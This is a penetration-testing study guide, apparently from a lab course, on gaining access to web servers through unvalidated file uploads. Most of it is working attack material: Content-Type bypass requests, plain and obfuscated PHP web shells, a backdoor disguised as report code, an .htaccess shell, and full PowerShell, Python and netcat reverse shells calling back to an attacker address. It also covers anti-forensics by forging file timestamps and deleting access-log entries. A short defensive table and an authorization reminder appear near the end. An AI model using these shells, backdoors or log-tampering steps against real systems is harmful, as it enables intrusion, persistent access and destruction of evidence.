# Web Shells — Initial Access & Post-Exploitation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ SHELLS_HUB]]

> [!TLDR]
> **WHEN:** A web application allows file uploads but lacks strict server-side validation, and the server processes server-side scripts (PHP, ASPX, JSP, etc.).
>
> **FLOW:** ENUMERATE UPLOAD POINTS → INTERCEPT REQUEST → BYPASS FILTERS (Content-Type/Extension) → UPLOAD SHELL → ACCESS & EXECUTE → UPGRADE TO REVERSE SHELL → CLEANUP
>
> **PRIMARY CHECKS:** Default credentials → Burp Suite Proxy → `Content-Type` manipulation → Upload directory execution permissions → Laudanum/Antak default paths
>
> **GOAL:** Gain OS-level command execution or establish a persistent reverse shell session through the browser by exploiting file upload vulnerabilities, blending malicious traffic with legitimate HTTP/HTTPS.

---

## 🎯 OBJECTIVE

Exploit file upload vulnerabilities in web applications to deploy and execute web shells (e.g., Laudanum, Antak). By bypassing client-side and server-side file type restrictions, attackers can execute arbitrary system commands, navigate the file system, pivot to other systems, and establish persistent access, transforming a web-level foothold into full OS compromise.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Directory brute-forcing to find upload endpoints or default panels
ffuf -w /usr/share/wordlists/dirb/common.txt -u http://172.16.5.25/FUZZ

# Check for default credentials on known applications (e.g., rConfig)
# Default: admin:admin
```

## Manual

### Application Mapping & Tech Stack Identification
1. Navigate to known upload vectors (e.g., `Devices > Vendors > Add Vendor` in rConfig).
2. Identify file type restrictions (e.g., UI only allows `.png`, `.jpg`, `.gif`).
3. Note the expected storage path for uploaded files (e.g., `/images/vendor/` or `\\files\`).
4. Identify server technology (IIS/ASPX, Apache/PHP, Tomcat/JSP) to select the appropriate shell.

### Payload Repository Locations (Default Distributions)
```bash
# Kali Linux / Parrot OS Default Paths
/usr/share/laudanum/
├── asp/      # Classic ASP (IIS)
├── aspx/     # ASP.NET (IIS)
├── jsp/      # Java Server Pages (Tomcat, WebLogic)
├── php/      # PHP (Apache, Nginx)
└── cfm/      # ColdFusion

/usr/share/nishang/Antak-WebShell/
├── antak.aspx  # Advanced ASP.NET/PowerShell web shell
└── Readme.md
```

> [!CHECK]  
> **Key Indicators of Vulnerability:**
> - Client-side validation only (easily bypassed by disabling JS or intercepting).
> - Server relies solely on `Content-Type` header rather than magic bytes or strict extension whitelisting.
> - Upload directories have execution permissions enabled (e.g., `.php` or `.aspx` files execute instead of downloading).
> - Default credentials (`admin:admin`) grant access to administrative upload panels.

---

# 🧭 02 — DECISION TREE

```text
                     FILE UPLOAD POINT IDENTIFIED
                          │
                          ▼
                 Attempt direct .php/.aspx upload
                          │
                          ▼
                 Is upload blocked by extension filter?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Intercept with    Access uploaded 
              Burp Suite        script directly
                    │                 │
                    ▼                 │
              Modify POST Request:    │
              1. Change Extension     │
                 (.php.txt, .php5)    │
              2. Change Content-Type  │
                 to 'image/gif'       │
                    │                 │
                    ▼                 │
              Forward request         │
              (may require 2x)        │
                    │                 │
                    └────────┬────────┘
                             ▼
                 Navigate to upload path 
                 (e.g., /images/vendor/shell.php)
                             │
                             ▼
                 Execute Commands / Spawn Reverse Shell
                             │
                             ▼
                           ROOT / WWW-DATA / IIS APPPOOL
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Content-Type Bypass (Laudanum Example)

> [!WHEN]  
> The application restricts uploads to image files, but the server only validates the `Content-Type` header, not the file extension or magic bytes.

### CHECK
- Target: rConfig 3.9.6 (or similar)
- Path: `Devices > Vendors > Add Vendor` → Vendor Logo
- Credentials: `admin` / `admin`
- Expected Storage: `/images/vendor/`

### EXPLOIT
1. **Prepare Payload:** Copy Laudanum shell.
   ```bash
   cp /usr/share/laudanum/php/shell.php /home/tester/connect.php
   ```
2. **Intercept:** In the browser, select `connect.php` and click "Save". Burp Suite intercepts the POST request.
3. **Modify Request:** Locate the file upload boundary and change the `Content-Type` from `application/x-php` to `image/gif`.

```http
POST /devices/vendors/add HTTP/1.1
Host: target.com
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

------WebKitFormBoundary...
Content-Disposition: form-data; name="logo"; filename="connect.php"
Content-Type: image/gif

<?php
if(isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?>
------WebKitFormBoundary...
```

4. **Forward:** Forward the request twice to ensure processing completes.
5. **Access:** Navigate to `http://172.16.5.25/images/vendor/connect.php?cmd=whoami` in the browser.

---

## Attack Vector 2 — Advanced ASPX Deployment (Antak Webshell)

> [!WHEN]  
> The target runs IIS/ASP.NET, and you need advanced features like native PowerShell execution, file upload/download UI, and built-in authentication.

### CHECK
- Target: Windows Server with IIS & ASP.NET Framework
- Source: `/usr/share/nishang/Antak-WebShell/antak.aspx`

### EXPLOIT
1. **Copy and Modify:**
   ```bash
   cp /usr/share/nishang/Antak-WebShell/antak.aspx /home/tester/Upload.aspx
   nano /home/tester/Upload.aspx
   ```
2. **Configure Authentication (Line 14):**
   ```csharp
   // Change default credentials to avoid signature detection
   if (Request.Form["userpassword"] == "htb-student" && Request.Form["password"] == "htb-student")
   ```
3. **Remove Signatures:** Delete ASCII art, author comments (`nikhil_mitt`, `labofapenetrationtester`), and change variable names (e.g., `userpassword` → `up`).
4. **Upload & Access:** Upload `Upload.aspx` to the target. Navigate to `http://status.inlanefreight.local/files/Upload.aspx`.
5. **Authenticate:** Enter `htb-student` / `htb-student` to access the PowerShell-themed interface.

---

## Attack Vector 3 — Custom & Stealth Shells

> [!WHEN]  
> Known shells (Laudanum/Antak) are flagged by WAF/AV, requiring custom, minimal, or obfuscated payloads.

### EXPLOIT — Minimal PHP Shell
```php
<?php
if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    system($_REQUEST['cmd']);
    echo "</pre>";
    die;
}
?>
```

### EXPLOIT — PHP Obfuscation (Bypass Signature Detection)
```php
<?php
// Variable function calls
$functions = array('system', 'exec', 'shell_exec');
$func = $functions[0];
$func($_GET['cmd']);

// Or Base64 encoded
eval(base64_decode('c3lzdGVtKCRfR0VUWydjbWQnXSk7'));
?>
```

### EXPLOIT — Persistence via .htaccess (Apache)
```apache
AddType application/x-httpd-php .htaccess
# <?php system($_GET['cmd']); ?>
```

### EXPLOIT — Steganographic Embedding
```php
<?php
// Legitimate-looking code
function generateReport($data) {
    return array_sum($data) / count($data);
}

// Hidden functionality
if($_GET['debug'] == 'admin') {
    eval($_POST['code']);
}
?>
```

---

## Attack Vector 4 — Shell Upgrades (Web Shell to Reverse Shell)

> [!WHEN]  
> The browser-based web shell is unstable, lacks interactivity, or you need to pivot/escalate privileges.

### EXPLOIT — PowerShell Reverse Shell (via Antak or PHP `system()`)
```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.12',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

### EXPLOIT — Python Reverse Shell (Linux)
```bash
python -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('10.10.14.12',4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(['/bin/sh','-i']);"
```

### EXPLOIT — Netcat Reverse Shell (Linux)
```bash
nc -e /bin/bash 10.10.14.12 4444
```

---

# 🧪 04 — VERIFICATION

After accessing the web shell or reverse shell:

```cmd
# Windows
systeminfo
whoami
hostname
ipconfig /all
Get-ComputerInfo
$PSVersionTable

# Linux
uname -a
whoami
hostname
ifconfig
cat /etc/passwd
```

> [!SUCCESS]  
> Expected elevated context: `www-data`, `apache`, `nginx`, `IIS APPPOOL`, or potentially `NT AUTHORITY\SYSTEM` / `root` if the web server is misconfigured.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Web shells are highly detectable. Remove all artifacts and cover tracks to maintain operational security and fulfill engagement cleanup requirements.

### Remove Payload
```bash
# Delete the uploaded shell
rm /var/www/html/images/vendor/connect.php
# OR
del C:\inetpub\wwwroot\files\Upload.aspx
```

### Timestamp Manipulation (Pre-Cleanup)
```bash
# Match timestamps to legitimate files before deletion to confuse forensic timelines
touch -r /var/www/html/index.php /var/www/html/shell.php
```

### Log Evasion (If Permitted by Scope)
```bash
# Clear specific access log entries (advanced, requires root/www-data write access)
sed -i '/connect.php/d' /var/log/apache2/access.log
```

### Documentation
- Record all attempted methods (successful and failed).
- Document payload names, exact file locations, and SHA1/MD5 hashes for client verification.

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
WEB SHELL DEPLOYMENT WORKFLOW
│
├── Upload point identified?
│      └── YES → Attempt direct .php/.aspx upload
│
├── Blocked by extension filter?
│      └── YES → Intercept with Burp Suite
│
├── Modify POST Request?
│      └── YES → Change Content-Type to 'image/gif' OR rename to .php.txt
│
├── Upload successful?
│      └── YES → Navigate to /images/vendor/shell.php
│
├── Command execution working?
│      └── YES → Upgrade to reverse shell (PowerShell/Python/NC) for stability
│
├── Need advanced features (SQL, Encoding)?
│      └── YES → Deploy Antak (ASPX) with custom credentials
│
└── Engagement ending?
       └── YES → Delete shell file → Document hashes → Clear logs
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal                      | Command / Syntax                                                                       |
| ------------------------- | -------------------------------------------------------------------------------------- |
| **Laudanum Default Path** | `/usr/share/laudanum/{php,aspx,jsp,asp}/`                                              |
| **Antak Default Path**    | `/usr/share/nishang/Antak-WebShell/antak.aspx`                                         |
| **Bypass Content-Type**   | Change `application/x-php` to `image/gif` in Burp                                      |
| **Minimal PHP Shell**     | `<?php if(isset($_REQUEST['cmd'])){ system($_REQUEST['cmd']); } ?>`                    |
| **PHP Obfuscation**       | `$a='system'; $b=$_GET['cmd']; $a($b);`                                                |
| **Antak Default Creds**   | `Disclaimer` / `ForLegitUseOnly` (Change immediately!)                                 |
| **PS Reverse Shell**      | `powershell -nop -c "$client = New-Object..."` (See Vector 4)                          |
| **Python Reverse Shell**  | `python -c "import socket,subprocess,os;..."`                                          |
| **.htaccess Shell**       | `AddType application/x-httpd-php .htaccess` + `<?php system... ?>`                     |
| **Match Timestamps**      | `touch -r /var/www/html/index.php /var/www/html/shell.php`                             |
| **Antak vs Laudanum**     | Antak = ASPX/PowerShell, Auth, Advanced UI. Laudanum = Multi-platform, basic, no auth. |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature | Mitigation |
|---|---|---|
| **Content-Type Bypass** | Web logs showing `.php`/`.aspx` files uploaded with `Content-Type: image/gif` | Implement strict server-side magic byte validation; enforce extension whitelisting. |
| **Web Shell Execution** | HTTP requests to upload directories containing script extensions | Disable script execution in upload directories (e.g., `php_flag engine off` in `.htaccess`). |
| **Signature Detection** | Known web shell strings (`Laudanum`, `nikhil_mitt`, `eval(base64_decode`) | Deploy WAF rules to detect and block known web shell signatures and obfuscation patterns. |
| **Reverse Shell Callback** | Outbound network connections from web server to external IPs on non-standard ports | Egress filtering; block outbound connections from `www-data`/`IIS APPPOOL` users. |
| **Behavioral Anomaly** | Unusual command execution patterns, abnormal file access, process creation | Enable PowerShell Script Block Logging; monitor web server access logs for suspicious URIs. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the server processes PHP/ASPX."**
> 
> The vulnerability is **the failure to strictly validate uploaded files on the server-side, combined with the execution of those files in a web-accessible directory.**

> [!TLDR]  
> **1. Identify upload vector → 2. Intercept with Burp → 3. Change Content-Type to `image/gif` or use double extensions → 4. Forward request → 5. Access shell path → 6. Execute commands / spawn reverse shell → 7. Delete payload and document.**

> [!WARNING]  
> **Web shells are inherently noisy and unstable.** Command chaining may fail, and automated cleanup routines may delete your payload. Always prioritize upgrading a basic web shell to a stable reverse shell as quickly as possible. **Remove all identifying markers** (ASCII art, author comments, default variables) from Laudanum/Antak shells before deployment to reduce signature-based detection. **Only deploy on authorized targets** with explicit written scope, and ensure complete removal post-engagement.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ SHELLS_HUB]]  ·  Manual home → [[README]]

